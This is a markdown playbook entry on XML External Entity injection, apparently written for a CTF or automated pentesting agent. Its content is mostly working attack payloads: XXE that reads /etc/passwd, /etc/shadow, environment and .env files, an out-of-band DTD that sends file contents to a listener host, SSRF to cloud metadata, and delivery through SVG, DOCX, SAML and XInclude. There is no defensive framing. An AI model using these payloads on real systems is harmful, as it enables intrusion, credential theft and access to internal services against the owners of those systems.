---
id: web/xxe
title: XML External Entity (XXE) Injection
domain: web
tags: [xxe, xml, xxe-blind, svg, docx, soap, saml, dtd, expect, ssrf]
triggers: [xml, soap, svg, docx, xlsx, saml, dtd, entity, parser, upload, content-type]
summary: Detect XXE in XML/SOAP/SAML/SVG/Office parsers, read files or SSRF, and exploit blind out-of-band channels.
---
# XML External Entity (XXE) Injection

## 1. Find XML Entry Points
- Content types: `application/xml`, `text/xml`, `application/soap+xml`, `image/svg+xml`, Office files (`docx`/`xlsx` = zip with `word/document.xml`), SAML assertions, RSS feeds, sitemap upload, config import.
- Parameters or bodies that are parsed as XML even if sent as JSON string.

## 2. Classic In-Band XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><name>&xxe;</name></root>
```
Windows: `file:///C:/Windows/win.ini`. PHP: `php://filter/convert.base64-encode/resource=/var/www/html/index.php` (wrap entity in `SYSTEM`).
- Test each XML field; if the response echoes the value, file content appears directly.
- Try `file:///flag`, `/flag.txt`, `/proc/self/environ`, app `.env`, `/etc/shadow`.

## 3. Blind XXE / OOB
When not reflected, use an external DTD hosted on a reachable listener (or `data://`/FTP if allowed):
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://<listener>/evil.dtd"> %xxe;]>
```
`evil.dtd`:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<listener>/?x=%file;'>">
%eval;
%exfil;
```
- Error-based blind XXE: reference a nonexistent local file to trigger parser error containing content (`file:///nonexistent/%file;`).
- FTP exfil works when HTTP outbound is blocked.

## 4. SSRF via XXE
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
```
Use XXE to hit internal services (Redis, cloud metadata) — see `web/ssrf` and `cloud/metadata-ssrf-chains`.

## 5. SVG / Office / SAML Paths
- SVG upload: embed `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///flag">]>` and reference `&xxe;` in `<text>`; then fetch rendered image.
- DOCX/XLSX: unzip, edit `word/document.xml` or `xl/sharedStrings.xml` to include DOCTYPE/entity, rezip, upload, download generated output.
- SAML: XML Signature Wrapping (XSW) + XXE in `Assertion`; test `<!DOCTYPE>` acceptance.
- XInclude when DOCTYPE is blocked:
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>
```

## 6. Parser-Specific Notes
- PHP libxml: `LIBXML_NOENT | LIBXML_DTDLOAD` needed; `expect://` only if expect ext installed.
- Java: most parsers block external entities by default in recent JDKs; try `jar:` or XInclude.
- Python lxml: `resolve_entities=True` required; check error messages.

## Pitfalls
- Some endpoints require `Content-Type: application/xml` explicitly; do not send JSON.
- URL-encode or base64-encode file content when it breaks XML syntax.
- Record the exact XML payload and retrieved file path in `facts.jsonl`.
